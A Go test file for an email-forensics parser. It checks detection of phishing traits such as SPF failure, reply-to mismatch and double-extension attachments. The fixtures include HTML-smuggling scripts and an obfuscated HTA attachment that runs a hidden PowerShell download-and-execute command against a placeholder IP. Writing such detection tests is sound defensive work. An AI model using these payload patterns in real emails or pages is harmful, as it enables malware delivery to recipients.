package emailmsg

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func writeTempEmail(t *testing.T, dir, rel string, content string) string {
	t.Helper()
	full := filepath.Join(dir, filepath.FromSlash(rel))
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.WriteFile(full, []byte(content), 0o600); err != nil {
		t.Fatalf("write: %v", err)
	}
	return full
}

func TestDetectAndConfirmContent(t *testing.T) {
	p := New()
	if p.Name() != "emailmsg@1" {
		t.Fatalf("unexpected parser name: %s", p.Name())
	}
	if p.ArtifactType() != model.ArtifactEmailMessage {
		t.Fatalf("unexpected artifact type: %s", p.ArtifactType())
	}

	detectCases := []struct {
		path string
		want bool
	}{
		{"Users/alice/Downloads/invoice.eml", true},
		{"evidence/mail.txt", true},
		{"evidence/captured_email_01.txt", true},
		{"evidence/EMAIL-alert.TXT", true},
		{"evidence/notes.txt", false},
		{"var/log/syslog", false},
		{"Users/alice/Downloads/._invoice.eml", false},
		{"", false},
	}
	for _, tc := range detectCases {
		if got := p.Detect(tc.path); got != tc.want {
			t.Errorf("Detect(%q) = %v, want %v", tc.path, got, tc.want)
		}
	}

	validEML := "Return-Path: <billing@sender.example.test>\r\n" +
		"Received: from mx.sender.example.test ([198.51.100.20])\r\n" +
		"\tby mx.corp.example.test with ESMTPS\r\n" +
		"From: Billing <billing@sender.example.test>\r\n" +
		"To: alice@example.test\r\n" +
		"Subject: Statement\r\n" +
		"Date: Tue, 01 Dec 2026 09:30:00 +0000\r\n\r\nBody"
	if !p.ConfirmContent([]byte(validEML)) {
		t.Error("ConfirmContent rejected valid RFC 5322 email")
	}

	// Non-email text files and logs must be rejected.
	invalidSamples := []string{
		"2026-12-01 09:30:00 INFO Server started on port 8080\nFrom: worker\nTo: queue\nSubject: ok\n",
		"Meeting notes for Tuesday\nFrom: Alice\nTo: Bob\nSubject: Agenda\n",
		"From: alice@example.test\nTo: bob@example.test\n\nMissing third required header\n",
		"Subject: Only subject\nDate: Tue, 01 Dec 2026 09:30:00 +0000\nMIME-Version: 1.0\n\nMissing From and To\n",
		"PK\x03\x04\x00\x00binary content",
		"",
	}
	for i, s := range invalidSamples {
		if p.ConfirmContent([]byte(s)) {
			t.Errorf("ConfirmContent accepted invalid sample %d: %q", i, s)
		}
	}
}

func TestParseEMLWithBase64HTMLSmugglingDoubleExtAttachment(t *testing.T) {
	dir := t.TempDir()
	p := New()

	smuggleHTML := `<!DOCTYPE html><html><body><script>
const b64 = "TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
const raw = atob(b64);
const u8 = new Uint8Array(raw.length);
for (let i = 0; i < raw.length; i++) { u8[i] = raw.charCodeAt(i) ^ 0x55; }
const blob = new Blob([u8], {type: "application/octet-stream"});
const link = document.createElement("a");
link.href = URL.createObjectURL(blob);
link.download = "Document_Package.iso";
link.click();
// fallback https://cdn.example.test/download/package.iso
</script></body></html>`

	sum := sha256.Sum256([]byte(smuggleHTML))
	wantSHA := hex.EncodeToString(sum[:])
	attB64 := base64.StdEncoding.EncodeToString([]byte(smuggleHTML))

	eml := "Return-Path: <bounce@mailer.example.test>\r\n" +
		"Received: from relay.internal.test ([10.0.0.5]) by mailbox.example.test; Tue, 01 Dec 2026 14:22:10 +0000\r\n" +
		"Received: from sender.example.test ([198.51.100.42]) by relay.internal.test; Tue, 01 Dec 2026 14:22:08 +0000\r\n" +
		"Authentication-Results: mx.example.test; spf=fail smtp.mailfrom=mailer.example.test; dkim=none\r\n" +
		"From: Accounts Payable <billing@partner.example.test>\r\n" +
		"Reply-To: urgent-pay@other.example.test\r\n" +
		"To: Alice <alice@example.test>\r\n" +
		"Subject: =?UTF-8?B?SW52b2ljZSAjODQyMQ==?=\r\n" +
		"Date: Tue, 01 Dec 2026 14:22:05 +0000\r\n" +
		"Message-ID: <msg-8421@mailer.example.test>\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: multipart/mixed; boundary=\"BND_OUTER\"\r\n" +
		"\r\n" +
		"--BND_OUTER\r\n" +
		"Content-Type: multipart/alternative; boundary=\"BND_ALT\"\r\n" +
		"\r\n" +
		"--BND_ALT\r\n" +
		"Content-Type: text/plain; charset=\"utf-8\"\r\n" +
		"Content-Transfer-Encoding: quoted-printable\r\n" +
		"\r\n" +
		"Please review the attached invoice or visit https://portal.example.test/inv=3D8421.\r\n" +
		"--BND_ALT\r\n" +
		"Content-Type: text/html; charset=\"utf-8\"\r\n" +
		"\r\n" +
		"<html><body><p>See <a href=\"https://portal.example.test/view?id=8421&amp;ref=1\">portal</a></p></body></html>\r\n" +
		"--BND_ALT--\r\n" +
		"--BND_OUTER\r\n" +
		"Content-Type: text/html; name=\"Invoice_8421.pdf.html\"\r\n" +
		"Content-Disposition: attachment; filename=\"Invoice_8421.pdf.html\"\r\n" +
		"Content-Transfer-Encoding: base64\r\n" +
		"\r\n" +
		attB64 + "\r\n" +
		"--BND_OUTER--\r\n"

	rel := "Users/alice/Downloads/phish.eml"
	full := writeTempEmail(t, dir, rel, eml)

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2 (message + attachment)", len(res.Events))
	}

	msgEv := res.Events[0]
	if msgEv.EventType != model.EventEmailMessage {
		t.Fatalf("events[0].EventType = %q, want %q", msgEv.EventType, model.EventEmailMessage)
	}
	wantTime := time.Date(2026, 12, 1, 14, 22, 5, 0, time.UTC)
	if !msgEv.Timestamp.Equal(wantTime) {
		t.Errorf("Timestamp = %v, want %v", msgEv.Timestamp, wantTime)
	}
	if msgEv.User != "alice" {
		t.Errorf("User = %q, want alice", msgEv.User)
	}
	if msgEv.Extra["mail_subject"] != "Invoice #8421" {
		t.Errorf("mail_subject = %q, want Invoice #8421", msgEv.Extra["mail_subject"])
	}
	if msgEv.Extra["sender_ip"] != "198.51.100.42" {
		t.Errorf("sender_ip = %q, want 198.51.100.42", msgEv.Extra["sender_ip"])
	}
	if msgEv.Extra["mail_received_hops"] != "2" {
		t.Errorf("mail_received_hops = %q, want 2", msgEv.Extra["mail_received_hops"])
	}
	if msgEv.Extra["reply_to_mismatch"] != "true" {
		t.Errorf("reply_to_mismatch = %q, want true", msgEv.Extra["reply_to_mismatch"])
	}
	if msgEv.Extra["attachment_count"] != "1" {
		t.Errorf("attachment_count = %q, want 1", msgEv.Extra["attachment_count"])
	}
	if msgEv.Extra["attachment_names"] != "Invoice_8421.pdf.html" {
		t.Errorf("attachment_names = %q", msgEv.Extra["attachment_names"])
	}
	if !strings.Contains(msgEv.Extra["auth_results"], "spf=fail") {
		t.Errorf("auth_results = %q, missing spf=fail", msgEv.Extra["auth_results"])
	}
	if !strings.Contains(msgEv.Extra["body_urls"], "https://portal.example.test/inv=8421") {
		t.Errorf("body_urls = %q, missing decoded QP URL", msgEv.Extra["body_urls"])
	}

	attEv := res.Events[1]
	if attEv.EventType != model.EventEmailAttachment {
		t.Fatalf("events[1].EventType = %q, want %q", attEv.EventType, model.EventEmailAttachment)
	}
	if attEv.Extra["filename"] != "Invoice_8421.pdf.html" {
		t.Errorf("filename = %q", attEv.Extra["filename"])
	}
	if attEv.Extra["sha256"] != wantSHA {
		t.Errorf("sha256 = %q, want %q", attEv.Extra["sha256"], wantSHA)
	}
	if attEv.Extra["double_extension"] != "true" {
		t.Errorf("double_extension = %q, want true", attEv.Extra["double_extension"])
	}
	if attEv.Extra["is_dangerous_ext"] != "true" {
		t.Errorf("is_dangerous_ext = %q, want true", attEv.Extra["is_dangerous_ext"])
	}
	if attEv.Extra["script_kind"] != "html_smuggling" {
		t.Errorf("script_kind = %q, want html_smuggling", attEv.Extra["script_kind"])
	}
	if !strings.Contains(attEv.Extra["script_indicators"], "html_smuggling_blob_download") {
		t.Errorf("script_indicators = %q, missing html_smuggling_blob_download", attEv.Extra["script_indicators"])
	}
	if !strings.Contains(attEv.Extra["extracted_urls"], "https://cdn.example.test/download/package.iso") {
		t.Errorf("extracted_urls = %q, missing extracted URL", attEv.Extra["extracted_urls"])
	}
	if attEv.Extra["decoded_preview"] == "" {
		t.Error("decoded_preview should be populated")
	}
}

func TestParseEMLWithBenignTextAttachment(t *testing.T) {
	dir := t.TempDir()
	p := New()

	txtBody := "Quarterly meeting agenda:\n1. Status updates\n2. Q&A\n"
	txtB64 := base64.StdEncoding.EncodeToString([]byte(txtBody))

	eml := "From: bob@example.test\r\n" +
		"Reply-To: bob@example.test\r\n" +
		"To: alice@example.test\r\n" +
		"Subject: Weekly Sync\r\n" +
		"Date: Wed, 02 Dec 2026 10:00:00 +0000\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: multipart/mixed; boundary=\"SIMPLE\"\r\n" +
		"\r\n" +
		"--SIMPLE\r\n" +
		"Content-Type: text/plain\r\n" +
		"\r\n" +
		"Hi Alice, agenda attached.\r\n" +
		"--SIMPLE\r\n" +
		"Content-Type: text/plain; name=\"agenda.txt\"\r\n" +
		"Content-Disposition: attachment; filename=\"agenda.txt\"\r\n" +
		"Content-Transfer-Encoding: base64\r\n" +
		"\r\n" +
		txtB64 + "\r\n" +
		"--SIMPLE--\r\n"

	rel := "evidence/mail.txt"
	full := writeTempEmail(t, dir, rel, eml)

	if !p.Detect(rel) {
		t.Fatalf("Detect(%q) = false, want true", rel)
	}
	if !p.ConfirmContent([]byte(eml)) {
		t.Fatal("ConfirmContent rejected valid mail.txt")
	}

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}
	msgEv := res.Events[0]
	if msgEv.Extra["reply_to_mismatch"] != "false" {
		t.Errorf("reply_to_mismatch = %q, want false", msgEv.Extra["reply_to_mismatch"])
	}

	attEv := res.Events[1]
	if attEv.Extra["filename"] != "agenda.txt" {
		t.Errorf("filename = %q, want agenda.txt", attEv.Extra["filename"])
	}
	if attEv.Extra["double_extension"] != "false" {
		t.Errorf("double_extension = %q, want false", attEv.Extra["double_extension"])
	}
	if attEv.Extra["is_dangerous_ext"] != "false" {
		t.Errorf("is_dangerous_ext = %q, want false", attEv.Extra["is_dangerous_ext"])
	}
	if attEv.Extra["script_kind"] != "" || attEv.Extra["script_indicators"] != "" {
		t.Errorf("benign txt attachment should not have script triage fields: kind=%q inds=%q",
			attEv.Extra["script_kind"], attEv.Extra["script_indicators"])
	}
}

func TestInlineHTMLSmugglingBodyEmitsAttachmentEvent(t *testing.T) {
	dir := t.TempDir()
	p := New()

	eml := "From: sender@example.test\r\n" +
		"To: alice@example.test\r\n" +
		"Subject: Delivery Notice\r\n" +
		"Date: Thu, 03 Dec 2026 11:15:00 +0000\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: text/html; charset=\"utf-8\"\r\n" +
		"\r\n" +
		`<html><body><script>
const d = atob("TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA");
const b = new Uint8Array(d.length);
for (let i = 0; i < d.length; i++) b[i] = d.charCodeAt(i);
const blob = new Blob([b], {type: "application/octet-stream"});
const a = document.createElement("a");
a.href = URL.createObjectURL(blob);
a.download = "parcel.zip";
a.click();
</script></body></html>`

	rel := "evidence/email_inline.txt"
	full := writeTempEmail(t, dir, rel, eml)

	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: rel})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2 (message + inline html smuggling event)", len(res.Events))
	}
	if res.Events[0].Extra["inline_html_smuggling"] != "true" {
		t.Errorf("expected inline_html_smuggling=true on message event")
	}
	if res.Events[1].EventType != model.EventEmailAttachment || res.Events[1].Extra["script_kind"] != "html_smuggling" {
		t.Errorf("unexpected inline triage event: type=%q kind=%q", res.Events[1].EventType, res.Events[1].Extra["script_kind"])
	}
}

func TestRejectNonEmailTextFile(t *testing.T) {
	dir := t.TempDir()
	p := New()

	full := writeTempEmail(t, dir, "mail.txt", "2026-12-01 08:00:00 WARN disk usage at 85%\n")
	_, err := p.Parse(full)
	if !errors.Is(err, ErrInvalidEmail) {
		t.Fatalf("Parse non-email = %v, want ErrInvalidEmail", err)
	}
}

func TestParseEMLWithBase64HTAScriptAttachmentTriage(t *testing.T) {
	dir := t.TempDir()
	p := New()

	inner := `var sh = new ActiveXObject("WScript.Shell"); sh.Run("powershell -nop -w hidden -c IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.63/loader.ps1')", 0);`
	var esc strings.Builder
	for i := 0; i < len(inner); i++ {
		const hexDigits = "0123456789abcdef"
		esc.WriteByte('%')
		esc.WriteByte(hexDigits[inner[i]>>4])
		esc.WriteByte(hexDigits[inner[i]&0x0f])
	}
	htaPayload := `<html><head><HTA:APPLICATION ID="inv" /></head><script language="JScript">eval(unescape("` + esc.String() + `"));</script></html>`
	attB64 := base64.StdEncoding.EncodeToString([]byte(htaPayload))

	eml := "From: vendor@example.test\r\n" +
		"To: alice@example.test\r\n" +
		"Subject: Remittance Advice\r\n" +
		"Date: Fri, 04 Dec 2026 08:00:00 +0000\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: multipart/mixed; boundary=\"HTA_BND\"\r\n" +
		"\r\n" +
		"--HTA_BND\r\n" +
		"Content-Type: text/plain\r\n\r\nSee attachment.\r\n" +
		"--HTA_BND\r\n" +
		"Content-Type: application/hta; name=\"remittance.invoice.hta\"\r\n" +
		"Content-Disposition: attachment; filename=\"remittance.invoice.hta\"\r\n" +
		"Content-Transfer-Encoding: base64\r\n\r\n" +
		attB64 + "\r\n" +
		"--HTA_BND--\r\n"

	full := writeTempEmail(t, dir, "Users/alice/Downloads/remittance.eml", eml)
	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: "Users/alice/Downloads/remittance.eml"})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2", len(res.Events))
	}
	att := res.Events[1]
	if att.Extra["double_extension"] != "true" {
		t.Errorf("double_extension = %q, want true", att.Extra["double_extension"])
	}
	if att.Extra["script_kind"] != "hta" {
		t.Errorf("script_kind = %q, want hta", att.Extra["script_kind"])
	}
	if !strings.Contains(att.Extra["deobfuscation_stages"], "unescape") {
		t.Errorf("deobfuscation_stages = %q, missing unescape", att.Extra["deobfuscation_stages"])
	}
	if !strings.Contains(att.Extra["extracted_urls"], "http://198.51.100.63/loader.ps1") {
		t.Errorf("extracted_urls = %q, missing decoded URL", att.Extra["extracted_urls"])
	}
}

func TestConfirmContentTruncated512ByteModernHeaders(t *testing.T) {
	p := New()
	eml := "Delivered-To: analyst@corp.example\r\n" +
		"Received-SPF: pass (mx.corp.example: domain of partner.example designates 198.51.100.54 as permitted sender) client-ip=198.51.100.54; envelope-from=notices@partner.example;\r\n" +
		"Authentication-Results: mx.corp.example;\r\n" +
		"\tdkim=pass;\r\n" +
		"\tspf=pass (mx.corp.example: domain of partner.example designates 198.51.100.54 as permitted sender) smtp.mailfrom=notices@partner.example;\r\n" +
		"\tdmarc=pass(p=reject dis=none) header.from=partner.example\r\n" +
		"ARC-Seal: i=1; a=rsa-sha256; t=1681203324; cv=none;\r\n" +
		"\td=corp.example; s=arc1;\r\n" +
		"\tb=" + strings.Repeat("A", 200) + "\r\n" +
		"ARC-Message-Signature: i=1; a=rsa-sha256; c=relaxed/relaxed; d=corp.example; s=arc1;\r\n" +
		"\tb=" + strings.Repeat("B", 200) + "\r\n" +
		"Return-Path: <notices@partner.example>\r\n" +
		"Date: Tue, 11 Apr 2023 08:55:21 +0000\r\n" +
		"To: analyst@corp.example\r\n" +
		"From: Partner Portal <notices@partner.example>\r\n" +
		"Subject: Quarterly Review\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: text/plain; charset=utf-8\r\n\r\n" +
		"Please review https://portal.partner.example/docs/q1\r\n"

	if strings.Index(eml, "From:") <= parsers.SniffLength {
		t.Fatalf("test fixture error: From: should appear past SniffLength (%d)", parsers.SniffLength)
	}
	if !p.ConfirmContent([]byte(eml[:parsers.SniffLength])) {
		t.Fatalf("ConfirmContent(first %d bytes) = false, want true when ARC/SPF headers precede From:", parsers.SniffLength)
	}
	dir := t.TempDir()
	full := writeTempEmail(t, dir, "Email.eml", eml)
	res, err := p.ParseWithContext(full, parsers.ParseContext{EvidencePath: "Email.eml"})
	if err != nil {
		t.Fatalf("ParseWithContext failed: %v", err)
	}
	if len(res.Events) != 1 || res.Events[0].Extra["mail_subject"] != "Quarterly Review" {
		t.Fatalf("unexpected parse result: %+v", res.Events)
	}
}
